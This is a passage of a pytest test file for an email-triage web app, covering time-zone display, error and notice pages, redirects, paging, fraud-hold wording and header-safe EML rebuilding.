    store = Store(settings.db_path)
    store.set_state("last_overnight_at", STAMP)
    return create_app(settings, store), store


def test_each_app_formats_times_in_its_own_zone_even_when_another_renders_mid_page(tmp_path):
    """An app's page shows times in its own zone though another app with another zone rendered in between."""
    app_ny, store_ny = _zoned_app(tmp_path / "ny", "America/New_York")
    app_la, _ = _zoned_app(tmp_path / "la", "America/Los_Angeles")
    client_ny, client_la = TestClient(app_ny), TestClient(app_la)
    assert ", 9am" in client_la.get("/").text

    real_get_state = store_ny.get_state
    interleaved = []

    def get_state_with_other_render(key, *args, **kwargs):
        if key == "last_overnight_at" and not interleaved:
            interleaved.append(client_la.get("/").status_code)
        return real_get_state(key, *args, **kwargs)

    store_ny.get_state = get_state_with_other_render
    page = client_ny.get("/").text
    assert interleaved == [200]
    assert ", 12pm" in page
    assert ", 9am" not in page
    assert 'data-tz="America/New_York"' in page


# The classic pages: refusals, notices, places and paging ---------------------------------------------------

# What a browser sends for a page it opens or a form it submits; a page's own script sends */*.
BROWSER = {"accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8", "origin": "http://testserver"}


@pytest.mark.parametrize(
    "path, status, said",
    [
        ("/digest?date=2020-01-01", 404, "No digest saved for 2020-01-01"),
        ("/digest/2020-01-01.html", 404, "No digest saved for 2020-01-01"),
        ("/folder/archive", 404, "Unknown folder"),
        ("/inbox/no-such-email", 404, "This email isn&#39;t here any more"),
        ("/inbox/no-such-email/files/1", 404, "This email isn&#39;t here any more"),
        ("/inbox/demo-inv-10482/files/99", 404, "No such file on this email"),
        ("/no-such-page", 404, "There is no page at this address"),
        ("/process", 405, "for a button"),
        ("/inbox?limit=many", 422, "couldn&#39;t be read"),
    ],
)
def test_a_page_that_isnt_there_says_so_on_a_page_with_the_menu(client, loaded, path, status, said):
    page = client.get(path, headers=BROWSER)
    assert page.status_code == status
    assert page.headers["content-type"].startswith("text/html")
    assert said in page.text and 'id="rail-nav"' in page.text and "{&#34;detail" not in page.text
    # A script (the pages' own, or the workspace's) still gets the reason as JSON.
    assert client.get(path).json()["detail"]


def test_the_api_answers_in_json_whoever_asks(client):
    reply = client.get("/api/digest?date=2020-01-01", headers={**PAGE, **BROWSER})
    assert reply.status_code == 404 and reply.json()["detail"] == "No digest saved for 2020-01-01"


def test_a_page_that_isnt_there_offers_the_way_back(client):
    page = client.get("/inbox/no-such-email", headers={**BROWSER, "referer": "http://testserver/actions?status=all&notice=x"}).text
    assert 'href="/actions?status=all"' in page
    elsewhere = client.get("/inbox/no-such-email", headers={**BROWSER, "referer": "http://elsewhere.example/actions"}).text
    assert "elsewhere.example" not in elsewhere and 'href="/"' in elsewhere


@pytest.mark.parametrize(
    "path, data, back, notice",
    [
        ("/inbox/demo-inv-10482/coding/revise", {"next": "/inbox/demo-inv-10482"}, "/inbox/demo-inv-10482?notice={}#coding", "coding-none"),
        ("/inbox/demo-inv-10482/coding/revise", {"next": "/coding?status=all"}, "/coding?status=all&notice={}#coding", "coding-none"),
        ("/inbox/demo-inv-10482/coding/revise", {"codes": "0000.0000"}, "/inbox/demo-inv-10482?notice={}#coding", "coding-unlisted"),
        ("/inbox/demo-newsletter/correct", {"category": "internal_fyi", "reason": "   "}, "/inbox/demo-newsletter?notice={}#correct", "correct-why"),
        ("/inbox/demo-newsletter/correct", {"category": "internal_fyi"}, "/inbox/demo-newsletter?notice={}#correct", "correct-why"),
        ("/inbox/demo-newsletter/correct", {"category": "internal_fyi", "reason": " ", "next": "/inbox"}, "/inbox?notice={}#correct", "correct-why"),
        ("/actions/no-such-task/complete?next=/actions%3Fstatus%3Dall", {}, "/actions?status=all&notice={}", "task-gone"),
        ("/actions/no-such-task/reopen", {}, "/actions?status=done&notice={}", "task-gone"),
        ("/inbox/no-such-email/done?next=/folder/important", {}, "/folder/important?notice={}", "mail-gone"),
        ("/inbox/no-such-email/later", {"until": "2026-09-28", "next": "/"}, "/?notice={}", "mail-gone"),
        ("/inbox/no-such-email/coding/confirm", {"next": "/coding"}, "/coding?notice={}#coding", "mail-gone"),
        ("/inbox/no-such-email/correct", {"category": "internal_fyi", "reason": "Not this.", "next": "/"}, "/?notice={}#correct", "mail-gone"),
    ],
)
def test_a_refused_form_goes_back_to_its_page_and_says_why(client, loaded, path, data, back, notice):
    refused = client.post(path, data=data, headers=BROWSER, follow_redirects=False)
    assert refused.status_code == 303, refused.text
    assert refused.headers["location"] == back.format(notice)
    page = client.get(refused.headers["location"], headers=BROWSER)
    assert page.status_code == 200 and html.escape(web.NOTICES[notice], quote=True).replace("&#x27;", "&#39;") in page.text


def test_a_form_refused_with_nowhere_to_go_back_to_is_a_page_too(client):
    refused = client.post("/settings/timezone", data={"zone": "Mars/Olympus"}, headers=BROWSER, follow_redirects=False)
    assert refused.status_code == 400 and "Unknown time zone" in refused.text and 'id="rail-nav"' in refused.text


def test_a_held_email_says_to_call_first_and_names_the_button(client, loaded):
    """No page asks for a "mark it safe" that no button is called: the call comes first, then Not fraud."""
    held = {"category": "payment_instruction_change", "reason": "It asks for new details."}  # one with a file
    client.post("/inbox/demo-inv-10482/correct", data=held)
    for where in ("/inbox/demo-bec-wire", "/inbox/demo-inv-10482", "/inbox/demo-inv-10482/preview", "/inbox/demo-inv-10482/file/1"):
        said = client.get(where).text
        assert "safe in the fraud check" not in said and "until you mark" not in said and "mark the email safe" not in said, where
    assert "until you have checked by phone and pressed Not fraud" in client.get("/inbox/demo-inv-10482/preview").text
    for words in (fraud.LOCKED_FILES, fraud.LOCKED_ORIGINAL, fraud.LOCKED_COPY, fraud.LOCKED_COPY_ORIGINAL, fraud.LOCKED_COPY_GONE):
        assert "mark it safe" not in words and "by phone" in words and "Not fraud" in words


def test_the_downloads_are_named_for_what_they_hold(client, loaded):
    """Every task, done ones too, is downloaded from Tasks, not from beside a mail list's Filter."""
    for where in ("/inbox", "/folder/important"):
        assert "/export/actions.csv" not in client.get(where).text, where
    assert "Download all tasks as a spreadsheet (CSV)</a>" in client.get("/actions").text
    client.post("/digest/rebuild")
    digest = client.get("/digest").text
    assert "Text to paste into an email or notes</summary>" in digest and "Markdown copy" not in digest


def test_no_bare_numbers_beside_the_importance_or_a_files_kind(client, loaded):
    page = client.get("/inbox/demo-inv-10482").text
    assert not re.search(r'class="pill \w+">\w+ · \d', page), "no score"
    assert "% sure</span>" in page and "% sure</small>" in client.get("/attachments").text
    client.post("/digest/rebuild")
    assert "Nothing undated is open." not in client.get("/digest").text


def test_an_old_notice_isnt_carried_to_the_next_action(client, loaded):
    """The page a form goes back to: its own address, without the notice of the action before."""
    task = loaded.list_actions(status="open")[0][0].id
    gone = client.post(f"/actions/{task}/complete", params={"next": "/actions?notice=corrected&status=all"}, follow_redirects=False)
    # The held email's only task: what the page now says of it, and not the notice from before.
    assert gone.headers["location"] == "/actions?status=all&last=held"
    done = client.post("/inbox/demo-newsletter/done", params={"next": "/?notice=corrected"}, follow_redirects=False)
    assert done.headers["location"] == "/?closed=0"
    fixed = client.post(
        "/inbox/demo-newsletter/correct",
        data={"category": "internal_fyi", "reason": "Internal weekly note.", "next": "/inbox?q=notice&notice=busy"},
        follow_redirects=False,
    )
    assert fixed.headers["location"] == "/inbox?q=notice&notice=corrected"
    assert 'name="next" value="/actions"' in client.get("/inbox/demo-newsletter/preview?next=/actions%3Fnotice%3Dcorrected").text


def test_done_in_a_folder_and_on_the_action_items_goes_back_to_the_same_list(client, loaded):
    """The same rows and tab, at the row beside the one dealt with."""
    rows = loaded.list_emails(folder="important", order="score")
    held = [fraud.attachments_locked(row) for row in rows]
    n = held.index(False)  # a held one has "Review warning" in place of Done
    first, second = rows[n].id, rows[n + 1].id
    page = client.get("/folder/important?limit=400&notice=busy").text
    back = f"/folder/important?limit=400#mail-{second}"
    assert f'action="/inbox/{first}/done?next={quote(back)}"' in page and f'id="mail-{second}"' in page
    assert not held[-1]
    last, before = rows[-1].id, rows[-2].id
    assert f'action="/inbox/{last}/done?next={quote(f"/folder/important?limit=400#mail-{before}")}"' in page

    tasks = client.get("/actions?status=all").text
    task = loaded.list_actions(status=None)[0][0].id
    assert f'action="/actions/{task}/complete?next={quote(f"/actions?status=all#task-{task}")}"' in tasks and f'id="task-{task}"' in tasks
    client.post(f"/actions/{task}/complete")
    assert f'action="/actions/{task}/reopen?next={quote(f"/actions?status=all#task-{task}")}"' in client.get("/actions?status=all").text


def test_the_overdue_number_is_the_same_on_every_tab(settings, loaded):
    client = TestClient(create_app(settings, loaded))
    late, due_today = [action.id for action, _email in loaded.list_actions(status="open")[:2]]
    with loaded.connect() as conn:
        conn.execute("UPDATE action_items SET due_date = '2026-12-01'")
        conn.execute("UPDATE action_items SET due_date = '2026-09-21' WHERE id = ?", (late,))
        conn.execute("UPDATE action_items SET due_date = '2026-09-22' WHERE id = ?", (due_today,))  # the sample's day
    for status in ("open", "all", "done", "nonsense"):
        assert "1 overdue" in client.get(f"/actions?status={status}").text, status
    client.post(f"/actions/{late}/complete")
    assert "0 overdue" in client.get("/actions?status=done").text


def test_the_full_email_page_marks_done_and_undoes_it(client, loaded):
    page = client.get("/inbox/demo-newsletter").text
    form = '<form method="post" action="/inbox/demo-newsletter/done?next=/inbox/demo-newsletter">'
    undo = '<form method="post" action="/inbox/demo-newsletter/done?undo=1&next=/inbox/demo-newsletter">'
    assert form in page and undo not in page
    done = client.post("/inbox/demo-newsletter/done?next=/inbox/demo-newsletter")
    assert undo in done.text and form not in done.text and "Marked done" in done.text
    assert form in client.post("/inbox/demo-newsletter/done?undo=1&next=/inbox/demo-newsletter").text


def _digests(store, count, first=date(2026, 1, 1)):
    with store.kept_open():  # opening and closing the database for each day took much of the time on Windows
        for i in range(count):
            day = first + timedelta(days=i)
            build_digest(store, as_of=day, generated_at=datetime.combine(day, datetime.min.time(), timezone.utc))


def test_every_past_digest_is_listed_and_steps_to_the_ones_beside_it(settings, store):
    _digests(store, 102)  # Jan 1 to April 12: more than the 100 a page shows
    client = TestClient(create_app(settings, store))
    old = client.get("/digest?date=2026-01-02").text
    assert 'href="/digest?date=2026-01-01"' in old and 'href="/digest?date=2026-01-03"' in old
    seen, path = [], "/digests"
    while path:
        page = client.get(path).text
        assert "of 102" in page
        seen += re.findall(r'class="subj" href="/digest\?date=([\d-]+)"', page)
        more = re.search(r'<a href="(/digests\?page=\d+)">Show 100 more</a>', page)
        path = more and more.group(1)
    assert len(seen) == 102 and seen == sorted(set(seen), reverse=True)


def test_the_fraud_page_lists_every_flagged_email_a_page_at_a_time(settings, loaded):
    base = loaded.get_email("demo-newsletter")
    with loaded.transaction() as conn:  # saved together: one at a time took most of the test's time on Windows
        for i in range(230):
            email = copy.deepcopy(base)
            email.id, email.read_as, email.attachments, email.actions, email.subject = f"caution-{i}", b"", [], [], f"Caution {i:03d}"
            loaded.upsert_email(email, conn=conn)
            loaded.save_fraud_check(email.id, level="caution", score=30, signals=[], at="2026-09-22T12:00:00+00:00", conn=conn)
    client = TestClient(create_app(settings, loaded))
    total = len(loaded.flagged(limit=1000))
    assert total >= 230
    first = client.get("/fraud").text
    counts = loaded.flagged_counts()
    assert counts["all"] == total and counts["caution"] >= 230
    assert f"{counts['held']} held, {counts['caution']} with a caution" in first and f"Showing 200 of {total}" in first
    second = client.get("/fraud?page=2").text
    listed = set(re.findall(r'data-email="([^"]+)"', first)) | set(re.findall(r'data-email="([^"]+)"', second))
    assert len(listed) == total and "Previous 200" in second
    assert len(client.get("/api/fraud", headers=PAGE).json()["flagged"]) == total


def test_a_row_you_cleared_says_cleared_not_held(client, loaded):
    """Held rows say "Held", the word the lists use. One you let go isn't held any more."""
    assert ">Held</span>" in client.get("/fraud").text
    client.post("/inbox/demo-bec-wire/fraud", data={"choice": "safe", "release": "1"})
    loaded.save_fraud_check("demo-bec-wire", level="high", score=90, signals=[], at="2026-09-22T12:00:00+00:00")
    page = client.get("/fraud").text
    (row,) = [row for row in page.split("<tr")[1:] if 'data-email="demo-bec-wire"' in row]
    assert ">Cleared</span>" in row and "Held" not in row.split("</td>")[0] and "Blocked" not in page


def test_mail_from_an_earlier_year_says_the_year(settings, loaded):
    client = TestClient(create_app(settings, loaded))
    assert "Sep 22, 2026" not in client.get("/inbox").text  # the sample's day: its own year isn't written
    with loaded.connect() as conn:
        conn.execute("UPDATE emails SET received_at = '2025-12-22T20:09:00+00:00' WHERE id = 'demo-newsletter'")
    assert "Dec 22, 2025, 3:09pm" in client.get("/inbox").text
    assert "Dec 22, 2025, 3:09pm" in client.get("/inbox/demo-newsletter").text
    detail = client.get("/api/mail/demo-newsletter", headers=PAGE).json()
    assert detail["when_full"] == "Dec 22, 2025, 3:09pm"


@pytest.mark.parametrize("break_", ["\u2028", "\u2029", "\x85", "\x0b", "\x0c", "\x1c", "\r\n"])
def test_rebuilt_eml_with_a_line_break_of_any_kind_in_the_subject_or_name(break_):
    email = SimpleNamespace(
        subject=f"Quarterly{break_}review", sender_name=f"Bo{break_}Li", sender_email="bo@li.example",
        received_at="2026-10-01T09:00:00Z", body_text="The report.",
    )
    data = web._rebuilt_eml(email)
    assert b"Subject: Quarterly review" in data
    assert b"Bo Li" in data
